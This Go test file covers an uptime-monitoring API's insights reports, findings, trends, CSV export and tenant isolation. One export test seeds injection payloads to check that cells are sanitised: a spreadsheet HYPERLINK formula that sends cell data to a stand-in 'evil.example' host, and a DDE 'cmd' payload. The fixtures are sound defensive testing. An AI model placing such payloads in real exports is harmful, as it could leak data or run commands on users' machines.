package insights_test

import (
	"context"
	"encoding/csv"
	"fmt"
	"strings"
	"testing"
	"time"

	"github.com/google/uuid"

	"github.com/vel-app/vel/api/internal/apitest"
	"github.com/vel-app/vel/api/internal/insights"
)

var ctx = context.Background()

type env struct {
	h      *apitest.Harness
	owner  *apitest.Client
	tenant uuid.UUID
}

func newEnv(t *testing.T) *env {
	h := apitest.New(t)
	owner := h.User("owner@example.test", "Acme")
	_, tenant := owner.IDs()
	return &env{h: h, owner: owner, tenant: tenant}
}

func (e *env) monitor(t *testing.T, name, target string) uuid.UUID {
	t.Helper()
	r := e.owner.Do("POST", "/v1/monitors", map[string]any{"name": name, "type": "http", "target": target})
	if r.Code != 201 {
		t.Fatalf("monitor %s: %d %s", name, r.Code, r.Body)
	}
	id := uuid.MustParse(r.Str("id"))
	// Seeded history reaches back months: the monitor must be as old as its data.
	e.sql(t, `UPDATE monitors SET created_at = $2 WHERE id = $1`, id, e.h.Clock.Now().Add(-400*24*time.Hour))
	return id
}

func (e *env) sql(t *testing.T, q string, args ...any) {
	t.Helper()
	if _, err := e.h.Env.Admin.Exec(ctx, q, args...); err != nil {
		t.Fatalf("%s: %v", q, err)
	}
}

// hours seeds one rollup row per hour for `days` days ending now. fail(hourIndex) says how many of 12 checks failed.
func (e *env) hours(t *testing.T, m uuid.UUID, days int, p95 func(h int) int, failed func(h int) int) {
	t.Helper()
	now := e.h.Clock.Now().UTC().Truncate(time.Hour)
	for h := 0; h < days*24; h++ {
		at := now.Add(-time.Duration(h+1) * time.Hour)
		f := 0
		if failed != nil {
			f = failed(h)
		}
		e.sql(t, `INSERT INTO check_rollups_hourly (tenant_id, monitor_id, region, hour, up_count, total_count, p50_ms, p95_ms) VALUES ($1, $2, 'eu', $3, $4, 12, $5, $6)`,
			e.tenant, m, at, 12-f, p95(h)/2, p95(h))
	}
}

func (e *env) incident(t *testing.T, m uuid.UUID, openedAgo time.Duration, lasted time.Duration) {
	t.Helper()
	opened := e.h.Clock.Now().Add(-openedAgo)
	if lasted < 0 {
		e.sql(t, `INSERT INTO incidents (tenant_id, monitor_id, title, severity, state, opened_at) VALUES ($1, $2, 'down', 'major', 'open', $3)`, e.tenant, m, opened)
		return
	}
	e.sql(t, `INSERT INTO incidents (tenant_id, monitor_id, title, severity, state, opened_at, resolved_at) VALUES ($1, $2, 'down', 'major', 'resolved', $3, $4)`, e.tenant, m, opened, opened.Add(lasted))
}

func (e *env) report(t *testing.T, c *apitest.Client, q string) map[string]any {
	t.Helper()
	r := c.Do("GET", "/v1/insights/report"+q, nil)
	if r.Code != 200 {
		t.Fatalf("report: %d %s", r.Code, r.Body)
	}
	return r.JSON()
}

func row(rep map[string]any, name string) map[string]any {
	for _, m := range rep["monitors"].([]any) {
		if mm := m.(map[string]any); mm["name"] == name {
			return mm
		}
	}
	return nil
}

func finding(rep map[string]any, id, monitor string) map[string]any {
	for _, i := range rep["insights"].([]any) {
		if m := i.(map[string]any); m["id"] == id && (monitor == "" || m["monitor"] == monitor) {
			return m
		}
	}
	return nil
}

func TestReportNumbersAreExactAndExplained(t *testing.T) {
	e := newEnv(t)
	web := e.monitor(t, "Web", "https://shop.example.com/")
	_ = e.monitor(t, "Silent", "https://silent.example.com/") // no data at all
	// 30 days of hourly data; the first day has 4 failed checks of 12 every hour.
	e.hours(t, web, 30, func(int) int { return 200 }, func(h int) int {
		if h < 24 {
			return 4
		}
		return 0
	})
	// Two overlapping incidents (45 minutes together) and one separate 15-minute incident.
	e.incident(t, web, 5*24*time.Hour, 30*time.Minute)
	e.incident(t, web, 5*24*time.Hour-15*time.Minute, 30*time.Minute)
	e.incident(t, web, 2*24*time.Hour, 15*time.Minute)

	rep := e.report(t, e.owner, "?days=30")
	web30 := row(rep, "Web")
	if web30["checks"].(float64) != 8640 {
		t.Fatalf("checks: %v", web30["checks"])
	}
	// 24 hours x 12 checks x 1/3 failed = 96 failures of 8640.
	if sr := web30["success_rate"].(float64); sr < 98.88 || sr > 98.90 {
		t.Fatalf("success rate %v", sr)
	}
	if web30["downtime_minutes"].(float64) != 60 || web30["incidents"].(float64) != 3 {
		t.Fatalf("downtime/incidents: %v %v", web30["downtime_minutes"], web30["incidents"])
	}
	wantUptime := 100 * (1 - 60.0/(30*24*60))
	if u := web30["uptime"].(float64); u < wantUptime-0.001 || u > wantUptime+0.001 {
		t.Fatalf("uptime %v, want %v", u, wantUptime)
	}
	if web30["mttr_minutes"].(float64) != 25 || web30["p95_typical_ms"].(float64) != 200 || web30["p95_worst_ms"].(float64) != 200 || web30["p50_typical_ms"].(float64) != 100 {
		t.Fatalf("mttr/latency: %v", web30)
	}
	silent := row(rep, "Silent")
	if silent["uptime"] != nil || silent["success_rate"] != nil || silent["checks"].(float64) != 0 {
		t.Fatalf("a monitor without data must not claim 100%%: %v", silent)
	}
	if f := finding(rep, "no_data", "Silent"); f == nil {
		t.Fatal("no_data finding missing")
	}
	totals := rep["totals"].(map[string]any)
	if totals["incidents"].(float64) != 3 || totals["downtime_minutes"].(float64) != 60 || totals["monitors"].(float64) != 2 || totals["findings"].(float64) < 1 {
		t.Fatalf("totals: %v", totals)
	}
	if notes := fmt.Sprint(rep["notes"]); !strings.Contains(notes, "deployment") {
		t.Fatalf("notes: %v", notes)
	}
	// A shorter window sees only what happened in it.
	short := row(e.report(t, e.owner, "?days=3"), "Web")
	if short["incidents"].(float64) != 1 || short["downtime_minutes"].(float64) != 15 {
		t.Fatalf("3 days: %v", short)
	}
}

func TestFindingsCarryTheirInputs(t *testing.T) {
	e := newEnv(t)
	m := e.monitor(t, "Checkout", "https://shop.example.com/")
	// p95 doubles in the last week (hours 0..167 are the newest).
	e.hours(t, m, 14, func(h int) int {
		if h < 168 {
			return 500
		}
		return 200
	}, nil)
	// Four incidents that all start around 03:00 UTC on different days.
	base := e.h.Clock.Now().UTC().Truncate(24 * time.Hour)
	for d := 1; d <= 4; d++ {
		opened := base.Add(-time.Duration(d)*24*time.Hour + 3*time.Hour + time.Duration(d*7)*time.Minute)
		e.sql(t, `INSERT INTO incidents (tenant_id, monitor_id, title, severity, state, opened_at, resolved_at) VALUES ($1, $2, 'down', 'major', 'resolved', $3, $4)`, e.tenant, m, opened, opened.Add(90*time.Minute))
	}
	rep := e.report(t, e.owner, "?days=14&slo=99.99")

	rec := finding(rep, "recurring_time", "Checkout")
	if rec == nil || rec["inputs"].(map[string]any)["window_start_utc_hour"].(float64) != 3 || rec["inputs"].(map[string]any)["distinct_days"].(float64) != 4 {
		t.Fatalf("recurring: %v", rec)
	}
	lat := finding(rep, "latency_regression", "Checkout")
	if lat == nil || lat["inputs"].(map[string]any)["recent_p95_ms"].(float64) != 500 || lat["inputs"].(map[string]any)["prior_p95_ms"].(float64) != 200 {
		t.Fatalf("latency: %v", lat)
	}
	slow := finding(rep, "slow_recovery", "Checkout")
	if slow == nil || slow["inputs"].(map[string]any)["mean_minutes"].(float64) != 90 {
		t.Fatalf("slow recovery: %v", slow)
	}
	below := finding(rep, "below_slo", "Checkout")
	if below == nil || below["inputs"].(map[string]any)["target_percent"].(float64) != 99.99 {
		t.Fatalf("below slo: %v", below)
	}
	// Findings are ordered by severity.
	sev := map[string]int{"high": 0, "medium": 1, "low": 2, "info": 3}
	last := -1
	for _, i := range rep["insights"].([]any) {
		s := sev[i.(map[string]any)["severity"].(string)]
		if s < last {
			t.Fatalf("findings out of order: %v", rep["insights"])
		}
		last = s
	}
	// A looser target removes the SLO finding but nothing else.
	if finding(e.report(t, e.owner, "?days=14&slo=95"), "below_slo", "") != nil {
		t.Fatal("95% target should be met")
	}
}

func TestCorrelationExpiriesAndBrowserChecks(t *testing.T) {
	e := newEnv(t)
	a := e.monitor(t, "Web", "https://shop.example.com/")
	b := e.monitor(t, "API", "https://shop.example.com:8443/v1")
	c := e.monitor(t, "Blog", "https://blog.example.net/")
	e.incident(t, a, 10*time.Hour, 20*time.Minute)
	e.incident(t, b, 10*time.Hour-3*time.Minute, 30*time.Minute)
	e.incident(t, c, 40*time.Hour, 10*time.Minute) // alone: not a cluster
	now := e.h.Clock.Now()
	e.sql(t, `INSERT INTO check_results (tenant_id, monitor_id, region, checked_at, ok, cert_not_after) VALUES ($1, $2, 'eu', $3, true, $4)`, e.tenant, a, now.Add(-time.Hour), now.Add(5*24*time.Hour))
	var dom uuid.UUID
	if err := e.h.Env.Admin.QueryRow(ctx, `INSERT INTO watched_domains (tenant_id, hostname, verification_method, verification_token, verified_at) VALUES ($1, 'shop.example.com', 'dns_txt', 'tok', now()) RETURNING id`, e.tenant).Scan(&dom); err != nil {
		t.Fatal(err)
	}
	e.sql(t, `INSERT INTO domain_expiry (domain_id, tenant_id, registrable, expires_at, checked_at) VALUES ($1, $2, 'example.com', $3, now())`, dom, e.tenant, now.Add(20*24*time.Hour))
	var chk uuid.UUID
	if err := e.h.Env.Admin.QueryRow(ctx, `INSERT INTO synthetic_checks (tenant_id, domain_id, name, steps) VALUES ($1, $2, 'Login flow', '{"steps":[{"action":"goto","path":"/"}]}') RETURNING id`, e.tenant, dom).Scan(&chk); err != nil {
		t.Fatal(err)
	}
	for i := 0; i < 10; i++ {
		e.sql(t, `INSERT INTO synthetic_runs (tenant_id, check_id, region, started_at, ok, duration_ms, failed_step) VALUES ($1, $2, 'eu', $3, $4, 900, CASE WHEN $4 THEN NULL ELSE 2 END)`, e.tenant, chk, now.Add(-time.Duration(i+1)*time.Hour), i >= 4)
	}

	rep := e.report(t, e.owner, "?days=7")
	cl := rep["clusters"].([]any)
	if len(cl) != 1 {
		t.Fatalf("clusters: %v", cl)
	}
	c0 := cl[0].(map[string]any)
	if c0["shared_host"] != "shop.example.com" || fmt.Sprint(c0["monitors"]) != "[API Web]" || len(c0["incident_ids"].([]any)) != 2 {
		t.Fatalf("cluster: %v", c0)
	}
	exp := rep["expiries"].([]any)
	if len(exp) != 2 || exp[0].(map[string]any)["kind"] != "certificate" || exp[0].(map[string]any)["days_left"].(float64) != 5 || exp[0].(map[string]any)["severity"] != "high" || exp[1].(map[string]any)["kind"] != "domain" || exp[1].(map[string]any)["severity"] != "low" {
		t.Fatalf("expiries: %v", exp)
	}
	if finding(rep, "expiry_certificate", "") == nil || finding(rep, "expiry_domain", "") == nil {
		t.Fatalf("expiry findings: %v", rep["insights"])
	}
	syn := rep["synthetic"].([]any)
	if len(syn) != 1 || syn[0].(map[string]any)["runs"].(float64) != 10 || syn[0].(map[string]any)["failures"].(float64) != 4 {
		t.Fatalf("synthetic: %v", syn)
	}
	if f := finding(rep, "synthetic_failing", "Login flow"); f == nil || f["inputs"].(map[string]any)["fail_rate"].(float64) != 0.4 {
		t.Fatalf("synthetic finding: %v", f)
	}
}

func TestTrendShowsGapsIncidentsAndMaintenance(t *testing.T) {
	e := newEnv(t)
	m := e.monitor(t, "Web", "https://shop.example.com/")
	other := e.monitor(t, "Other", "https://other.example.com/")
	// Data for days 0-2 and 5-6 only: days 3 and 4 are a gap.
	now := e.h.Clock.Now().UTC().Truncate(time.Hour)
	for h := 0; h < 7*24; h++ {
		day := h / 24
		if day == 3 || day == 4 {
			continue
		}
		e.sql(t, `INSERT INTO check_rollups_hourly (tenant_id, monitor_id, region, hour, up_count, total_count, p95_ms) VALUES ($1, $2, 'eu', $3, 12, 12, 250)`, e.tenant, m, now.Add(-time.Duration(h+1)*time.Hour))
	}
	e.incident(t, m, 30*time.Hour, 90*time.Minute)
	// A one-off window for this monitor only, a weekly window for everything, and one for the other monitor.
	var one, weekly, foreign uuid.UUID
	start := now.Add(-50 * time.Hour)
	for q, dst := range map[string]*uuid.UUID{"one": &one, "weekly": &weekly, "foreign": &foreign} {
		rec, st := "none", start
		if q == "weekly" {
			rec, st = "weekly", now.Add(-30*24*time.Hour+2*time.Hour)
		}
		if err := e.h.Env.Admin.QueryRow(ctx, `INSERT INTO maintenance_windows (tenant_id, name, starts_at, ends_at, recurrence) VALUES ($1, $2, $3, $4, $5) RETURNING id`, e.tenant, q, st, st.Add(time.Hour), rec).Scan(dst); err != nil {
			t.Fatal(err)
		}
	}
	e.sql(t, `INSERT INTO maintenance_window_monitors (tenant_id, window_id, monitor_id) VALUES ($1, $2, $3)`, e.tenant, one, m)
	e.sql(t, `INSERT INTO maintenance_window_monitors (tenant_id, window_id, monitor_id) VALUES ($1, $2, $3)`, e.tenant, foreign, other)

	r := e.owner.Do("GET", "/v1/insights/monitors/"+m.String()+"?days=7", nil)
	if r.Code != 200 {
		t.Fatalf("trend: %d %s", r.Code, r.Body)
	}
	j := r.JSON()
	days := j["days"].([]any)
	if len(days) < 7 || len(days) > 8 {
		t.Fatalf("days: %d", len(days))
	}
	gaps, withData, downMinutes := 0, 0, 0.0
	for _, d := range days {
		dm := d.(map[string]any)
		if dm["success_rate"] == nil {
			gaps++
		} else {
			withData++
		}
		downMinutes += dm["downtime_minutes"].(float64)
	}
	if gaps < 1 || withData < 4 || downMinutes != 90 {
		t.Fatalf("gaps %d, with data %d, downtime %v: %v", gaps, withData, downMinutes, days)
	}
	kinds := map[string]int{}
	for _, a := range j["annotations"].([]any) {
		am := a.(map[string]any)
		kinds[am["kind"].(string)]++
		if am["title"] == "foreign" {
			t.Fatal("another monitor's maintenance window was shown")
		}
	}
	if kinds["incident"] != 1 || kinds["maintenance"] < 2 {
		t.Fatalf("annotations: %v", j["annotations"])
	}
	if r := e.owner.Do("GET", "/v1/insights/monitors/"+uuid.NewString(), nil); r.Code != 404 {
		t.Fatalf("unknown monitor: %d", r.Code)
	}
	if r := e.owner.Do("GET", "/v1/insights/monitors/not-a-uuid", nil); r.Code != 404 {
		t.Fatalf("bad id: %d", r.Code)
	}
}

func TestExportsAreSafeCSV(t *testing.T) {
	e := newEnv(t)
	evil := e.monitor(t, `=HYPERLINK("http://evil.example/?x="&A1,"click")`, "https://shop.example.com/")
	e.hours(t, evil, 2, func(int) int { return 120 }, nil)
	e.sql(t, `INSERT INTO incidents (tenant_id, monitor_id, title, severity, state, opened_at, resolved_at) VALUES ($1, $2, '@SUM(1+1)*cmd|''/c calc''!A0', 'major', 'resolved', now() - interval '3 hours', now() - interval '2 hours')`, e.tenant, evil)
	e.sql(t, `INSERT INTO incidents (tenant_id, title, severity, state, opened_at, resolved_at) VALUES ($1, 'manual, with "quotes"', 'minor', 'resolved', now() - interval '5 hours', now() - interval '4 hours')`, e.tenant)

	for kind, wantRows := range map[string]int{"monitors": 2, "incidents": 3} {
		r := e.owner.Do("GET", "/v1/insights/export?kind="+kind+"&days=7", nil)
		if r.Code != 200 || !strings.HasPrefix(r.Header.Get("Content-Type"), "text/csv") || !strings.Contains(r.Header.Get("Content-Disposition"), "attachment") || r.Header.Get("X-Content-Type-Options") != "nosniff" || r.Header.Get("Cache-Control") != "private, no-store" {
			t.Fatalf("%s: %d %v", kind, r.Code, r.Header)
		}
		recs, err := csv.NewReader(strings.NewReader(string(r.Body))).ReadAll()
		if err != nil || len(recs) != wantRows {
			t.Fatalf("%s: %d rows, %v\n%s", kind, len(recs), err, r.Body)
		}
		for _, rec := range recs[1:] {
			for _, cell := range rec {
				if cell != "" && strings.ContainsRune("=+-@\t\r", rune(cell[0])) {
					t.Errorf("%s: unsafe cell %q", kind, cell)
				}
			}
		}
	}
	body := e.owner.Do("GET", "/v1/insights/export?kind=incidents&days=7", nil).Body
	if !strings.Contains(string(body), `"manual, with ""quotes"""`) {
		t.Fatalf("quoting: %s", body)
	}
	if got := insights.SafeCell("=1+1"); got != "'=1+1" || insights.SafeCell("plain") != "plain" || insights.SafeCell("") != "" {
		t.Fatal("SafeCell")
	}
	for _, q := range []string{"?kind=users", "", "?kind=monitors&days=0x", "?kind=monitors&days=401", "?kind=incidents&days=-3"} {
		if r := e.owner.Do("GET", "/v1/insights/export"+q, nil); r.Code != 422 {
			t.Errorf("%q: %d", q, r.Code)
		}
	}
}

func TestParametersPermissionsAndIsolation(t *testing.T) {
	e := newEnv(t)
	m := e.monitor(t, "Secret service", "https://private.example.com/")
	e.hours(t, m, 2, func(int) int { return 100 }, nil)
	e.incident(t, m, 3*time.Hour, 20*time.Minute)
	if r := e.h.NewClient().Do("GET", "/v1/insights/report", nil); r.Code != 401 {
		t.Fatalf("anonymous: %d", r.Code)
	}
	viewer := e.h.Member(e.owner, "viewer@example.test", "viewer")
	if r := viewer.Do("GET", "/v1/insights/report", nil); r.Code != 200 {
		t.Fatalf("a viewer may read reports: %d", r.Code)
	}
	for _, q := range []string{"?days=0.5", "?days=abc", "?days=401", "?days=-1", "?slo=abc", "?slo=10", "?slo=101"} {
		if r := e.owner.Do("GET", "/v1/insights/report"+q, nil); r.Code != 422 {
			t.Errorf("%q: %d %s", q, r.Code, r.Body)
		}
	}
	if r := e.owner.Do("GET", "/v1/insights/report?days=400", nil); r.Code != 200 {
		t.Fatalf("400 days: %d", r.Code)
	}
	other := e.h.User("other@example.test", "Other")
	rep := e.report(t, other, "")
	if len(rep["monitors"].([]any)) != 0 || len(rep["insights"].([]any)) != 0 || strings.Contains(fmt.Sprint(rep), "Secret service") {
		t.Fatalf("another team sees our data: %v", rep)
	}
	if r := other.Do("GET", "/v1/insights/monitors/"+m.String(), nil); r.Code != 404 {
		t.Fatalf("trend of another team's monitor: %d", r.Code)
	}
	if strings.Contains(string(other.Do("GET", "/v1/insights/export?kind=incidents", nil).Body), "Secret service") {
		t.Fatal("export leaks")
	}
	// Targets are never part of a report.
	if strings.Contains(string(e.owner.Do("GET", "/v1/insights/report", nil).Body), "private.example.com") {
		t.Fatal("a monitor target appeared in the report")
	}
}
